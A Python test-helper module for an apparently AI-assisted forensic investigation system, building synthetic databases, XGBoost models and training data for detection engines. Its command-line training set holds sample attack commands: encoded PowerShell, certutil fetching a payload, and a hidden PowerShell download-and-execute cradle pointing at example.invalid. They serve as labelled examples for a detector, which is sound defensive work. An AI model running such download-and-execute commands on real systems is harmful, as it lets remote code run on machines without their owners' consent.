"""Shared helpers for the AI-Assisted Digital Forensic Investigation and Intelligent Case Management System sidecar test suite.

The tests are self-contained: synthetic workspaces, SQLite databases and
XGBoost models are built in temporary directories so nothing depends on the
project's raw evidence or production models. Optional parity checks against
the project's backend copies live in ``test_features.py`` and are skipped if
those copies or their optional dependencies are absent.
"""
from __future__ import annotations

import contextlib
import csv
import io
import json
import sqlite3
import sys
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, Iterable, Mapping, Sequence

ENGINE_DIR = Path(__file__).resolve().parents[1]
if str(ENGINE_DIR) not in sys.path:
    sys.path.insert(0, str(ENGINE_DIR))

import numpy as np
import pandas as pd
import xgboost as xgb

from context import Emitter, JobContext
from features import CMD_FEATURE_NAMES, FAMILIES, MODEL_FEATURES, SIGNALS

REPO_ROOT = ENGINE_DIR.parent.parent
BACKEND_ROOT = REPO_ROOT / "backend"


class CaptureEmitter(Emitter):
    """Emitter that records event dictionaries instead of writing stdout."""

    def __init__(self, job_id: str = "test-job") -> None:
        super().__init__(job_id)
        self.events: list[dict[str, Any]] = []

    def send(self, event_type: str, **fields: Any) -> None:
        self.events.append({"type": event_type, "job_id": self.job_id, **fields})

    def of_type(self, event_type: str) -> list[dict[str, Any]]:
        return [event for event in self.events if event["type"] == event_type]


@contextlib.contextmanager
def captured_stdout():
    buffer = io.StringIO()
    with contextlib.redirect_stdout(buffer):
        yield buffer


def parse_protocol_lines(text: str) -> list[dict[str, Any]]:
    lines = [line for line in text.splitlines() if line.strip()]
    return [json.loads(line) for line in lines]


def make_ctx(
    workspace: Path,
    *,
    payload: Mapping[str, Any] | None = None,
    kind: str = "train",
    db_path: Path | str | None = None,
    emitter: Emitter | None = None,
    project_root: Path | str | None = None,
    job_id: str = "job-test",
    extra: Mapping[str, Any] | None = None,
) -> JobContext:
    request: dict[str, Any] = {
        "job_id": job_id,
        "kind": kind,
        "payload": dict(payload or {}),
        "workspace": str(workspace),
        "project_root": str(project_root or workspace),
    }
    if db_path is not None:
        request["db_path"] = str(db_path)
    if extra:
        request.update(extra)
    return JobContext(request, emitter or CaptureEmitter(job_id))


DB_SCHEMA = """
CREATE TABLE IF NOT EXISTS cases (
    id       INTEGER PRIMARY KEY,
    name     TEXT NOT NULL,
    label    INTEGER,
    source   TEXT,
    kind     TEXT NOT NULL DEFAULT 'case'
);
CREATE TABLE IF NOT EXISTS features (
    id             INTEGER PRIMARY KEY AUTOINCREMENT,
    case_id        INTEGER NOT NULL,
    engine         TEXT NOT NULL,
    schema_version TEXT,
    payload_json   TEXT NOT NULL,
    feature_status TEXT
);
CREATE TABLE IF NOT EXISTS models (
    id                     INTEGER PRIMARY KEY,
    engine                 TEXT NOT NULL,
    version                TEXT,
    path                   TEXT,
    manifest_path          TEXT,
    sha256                 TEXT,
    params_json            TEXT,
    metrics_json           TEXT,
    trained_at             TEXT,
    created_at             TEXT DEFAULT CURRENT_TIMESTAMP,
    dataset_id             INTEGER,
    dataset_name           TEXT,
    dataset_sha256         TEXT,
    feature_schema_version TEXT,
    split_json             TEXT,
    validation_status      TEXT,
    validation_note        TEXT,
    retired_at             TEXT
);
CREATE TABLE IF NOT EXISTS model_registry (
    model_id     INTEGER NOT NULL,
    engine       TEXT NOT NULL,
    role         TEXT,
    activated_at TEXT,
    PRIMARY KEY (model_id, engine)
);
"""


def create_db(
    path: Path | str,
    *,
    cases: Iterable[Mapping[str, Any]] = (),
    features: Iterable[Mapping[str, Any]] = (),
    models: Iterable[Mapping[str, Any]] = (),
    registry: Iterable[Mapping[str, Any]] = (),
) -> Path:
    db_path = Path(path)
    db_path.parent.mkdir(parents=True, exist_ok=True)
    connection = sqlite3.connect(str(db_path))
    try:
        connection.executescript(DB_SCHEMA)
        for case in cases:
            connection.execute(
                "INSERT INTO cases(id, name, label, source, kind) VALUES (?, ?, ?, ?, ?)",
                (
                    case["id"],
                    case["name"],
                    case.get("label"),
                    case.get("source"),
                    case.get("kind", "case"),
                ),
            )
        for feature in features:
            payload = feature.get("payload_json", {})
            if not isinstance(payload, str):
                payload = json.dumps(payload, ensure_ascii=False)
            connection.execute(
                "INSERT INTO features(id, case_id, engine, schema_version, payload_json, feature_status) "
                "VALUES (?, ?, ?, ?, ?, ?)",
                (
                    feature.get("id"),
                    feature["case_id"],
                    feature.get("engine", "eventlog"),
                    feature.get("schema_version"),
                    payload,
                    feature.get("feature_status"),
                ),
            )
        for model in models:
            connection.execute(
                "INSERT INTO models(id, engine, version, path, manifest_path, sha256, params_json, metrics_json, "
                "validation_status, validation_note, feature_schema_version, retired_at) "
                "VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)",
                (
                    model["id"],
                    model["engine"],
                    model.get("version"),
                    model.get("path"),
                    model.get("manifest_path"),
                    model.get("sha256"),
                    model.get("params_json"),
                    model.get("metrics_json"),
                    model.get("validation_status"),
                    model.get("validation_note"),
                    model.get("feature_schema_version"),
                    model.get("retired_at"),
                ),
            )
        for entry in registry:
            connection.execute(
                "INSERT INTO model_registry(model_id, engine, role, activated_at) VALUES (?, ?, ?, ?)",
                (entry["model_id"], entry["engine"], entry.get("role", "default"), entry.get("activated_at")),
            )
        connection.commit()
    finally:
        connection.close()
    return db_path


def train_model(
    path: Path | str,
    feature_names: Sequence[str],
    rows: Sequence[Sequence[float]],
    labels: Sequence[int],
    *,
    seed: int = 7,
    n_estimators: int = 12,
) -> Path:
    model_path = Path(path)
    model_path.parent.mkdir(parents=True, exist_ok=True)
    frame = pd.DataFrame([list(row) for row in rows], columns=list(feature_names), dtype=float)
    target = pd.Series(list(labels), dtype=int)
    classifier = xgb.XGBClassifier(
        n_estimators=n_estimators,
        max_depth=2,
        learning_rate=0.3,
        subsample=1.0,
        colsample_bytree=1.0,
        min_child_weight=1,
        eval_metric="logloss",
        tree_method="hist",
        n_jobs=1,
        random_state=seed,
        verbosity=0,
    )
    classifier.fit(frame, target)
    classifier.save_model(str(model_path))
    return model_path


def synthetic_feature_rows(
    feature_names: Sequence[str],
    *,
    count: int = 24,
    seed: int = 3,
    positive_shift: float = 2.0,
) -> tuple[list[list[float]], list[int]]:
    rng = np.random.default_rng(seed)
    labels = [index % 2 for index in range(count)]
    rows: list[list[float]] = []
    for label in labels:
        values = rng.normal(0.0, 0.5, size=len(feature_names))
        if label == 1:
            values[: min(2, len(values))] += positive_shift
        rows.append([round(float(value), 5) for value in values])
    return rows, labels


def train_synthetic_model(
    path: Path | str,
    feature_names: Sequence[str],
    *,
    count: int = 24,
    seed: int = 3,
    positive_shift: float = 2.0,
    n_estimators: int = 12,
) -> Path:
    rows, labels = synthetic_feature_rows(
        feature_names, count=count, seed=seed, positive_shift=positive_shift
    )
    return train_model(path, feature_names, rows, labels, seed=seed, n_estimators=n_estimators)


def eventlog_payload(
    *,
    total_events: float = 240.0,
    window_minutes: float = 10.0,
    baseline_total_events: float = 100.0,
    baseline_minutes: float = 10.0,
    signal_overrides: Mapping[str, float] | None = None,
    baseline_signal_overrides: Mapping[str, float] | None = None,
) -> dict[str, Any]:
    family_shares = {
        "auth": 1 / 3,
        "process": 5 / 24,
        "account": 1 / 24,
        "persistence": 1 / 8,
        "scripting": 1 / 6,
        "lateral": 1 / 12,
        "antiforensics": 1 / 24,
    }
    families = {family: round(total_events * family_shares[family], 2) for family in FAMILIES}
    baseline_families = {
        family: round(baseline_total_events * family_shares[family], 2) for family in FAMILIES
    }
    signals = {signal: 0.0 for signal in SIGNALS}
    signals["process_access"] = 2.0
    signals["service_install"] = 1.0
    if signal_overrides:
        signals.update({name: float(value) for name, value in signal_overrides.items()})
    baseline_signals = {signal: 0.0 for signal in SIGNALS}
    baseline_signals["process_access"] = 1.0
    if baseline_signal_overrides:
        baseline_signals.update(
            {name: float(value) for name, value in baseline_signal_overrides.items()}
        )
    return {
        "total_events": float(total_events),
        "window_minutes": float(window_minutes),
        "family_totals": families,
        "signals": signals,
        "baseline_total_events": float(baseline_total_events),
        "baseline_minutes": float(baseline_minutes),
        "baseline_family_totals": baseline_families,
        "baseline_signals": baseline_signals,
    }


def model_row(
    model_id: int,
    engine: str,
    path: Path | str,
    *,
    version: str | None = None,
    validation_status: str | None = "validated_oof",
    feature_schema_version: str | None = None,
    validation_note: str | None = None,
    metrics: Mapping[str, Any] | None = None,
) -> dict[str, Any]:
    return {
        "id": model_id,
        "engine": engine,
        "version": version or f"{engine}-test-model",
        "path": str(Path(path).resolve()),
        "validation_status": validation_status,
        "validation_note": validation_note,
        "feature_schema_version": feature_schema_version,
        "metrics_json": json.dumps(metrics) if metrics is not None else None,
    }


def eventlog_training_frame(*, groups: int = 6, per_group: int = 4) -> pd.DataFrame:
    """Raw-count Event Log training frame with both classes in every group."""
    rows: list[dict[str, Any]] = []
    for group_index in range(groups):
        for row_index in range(per_group):
            label = row_index % 2
            total = 60 + 10 * row_index + group_index
            families = {
                "auth": 20 + group_index,
                "process": 10 + row_index,
                "account": 4,
                "persistence": 6 + label * 3,
                "scripting": 8 + label * 2,
                "lateral": 5,
                "antiforensics": 7 + label * 4,
            }
            total = sum(families.values())
            signals = {signal: 0 for signal in SIGNALS}
            signals["injection"] = label * 2
            signals["process_access"] = 1 + group_index % 2
            signals["service_install"] = label
            baseline_families = {
                "auth": 22,
                "process": 10,
                "account": 4,
                "persistence": 4,
                "scripting": 6,
                "lateral": 5,
                "antiforensics": 4,
            }
            baseline_total = sum(baseline_families.values())
            baseline_signals = {signal: 0 for signal in SIGNALS}
            baseline_signals["process_access"] = 1
            row: dict[str, Any] = {
                "case_id": f"host-{group_index}",
                "label": label,
                "total_events": total,
                "window_minutes": 10,
                "baseline_total_events": baseline_total,
                "baseline_minutes": 10,
            }
            row.update(families)
            row.update(signals)
            row.update({f"baseline_{name}": value for name, value in baseline_families.items()})
            row.update({f"baseline_{name}": value for name, value in baseline_signals.items()})
            rows.append(row)
    return pd.DataFrame(rows)


def write_csv(path: Path | str, frame: pd.DataFrame) -> Path:
    target = Path(path)
    target.parent.mkdir(parents=True, exist_ok=True)
    frame.to_csv(target, index=False, encoding="utf-8")
    return target


def memory_training_frame(features: Sequence[str], *, groups: int = 6, per_group: int = 4) -> pd.DataFrame:
    rng = np.random.default_rng(11)
    rows: list[dict[str, Any]] = []
    for group_index in range(groups):
        for row_index in range(per_group):
            label = row_index % 2
            record: dict[str, Any] = {
                "case_id": f"case-{group_index}",
                "label": label,
            }
            for index, name in enumerate(features):
                value = float(rng.uniform(0, 25)) + (12.0 if label else 0.0) * (1 if index < 2 else 0)
                record[name] = round(value, 4)
            rows.append(record)
    return pd.DataFrame(rows)


def cmdline_training_frame(*, groups: int = 6, per_group: int = 4) -> pd.DataFrame:
    benign = [
        "notepad.exe C:\\Windows\\System32\\drivers\\etc\\hosts",
        "explorer.exe /e,C:\\Users\\analyst\\Documents",
        "svchost.exe -k netsvcs -p",
        "cmd.exe /c dir C:\\Windows\\System32",
    ]
    malicious = [
        "powershell.exe -NoProfile -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=",
        "certutil.exe -urlcache -split -f http://example.invalid/payload.bin C:\\Users\\Public\\payload.bin",
        "rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication\"",
        "cmd.exe /c powershell -w hidden -nop -c iex (New-Object Net.WebClient).DownloadString('http://example.invalid/a')",
    ]
    rows: list[dict[str, Any]] = []
    for group_index in range(groups):
        for row_index in range(per_group):
            label = row_index % 2
            rows.append(
                {
                    "source": f"source-{group_index}",
                    "command": (malicious if label else benign)[(row_index + group_index) % 4],
                    "label": label,
                }
            )
    return pd.DataFrame(rows)


def utc_stamp() -> str:
    return datetime.now(timezone.utc).isoformat()


__all__ = [
    "BACKEND_ROOT",
    "CMD_FEATURE_NAMES",
    "CaptureEmitter",
    "ENGINE_DIR",
    "FAMILIES",
    "MODEL_FEATURES",
    "REPO_ROOT",
    "SIGNALS",
    "captured_stdout",
    "cmdline_training_frame",
    "create_db",
    "eventlog_payload",
    "eventlog_training_frame",
    "make_ctx",
    "memory_training_frame",
    "model_row",
    "parse_protocol_lines",
    "synthetic_feature_rows",
    "train_model",
    "train_synthetic_model",
    "utc_stamp",
    "write_csv",
]
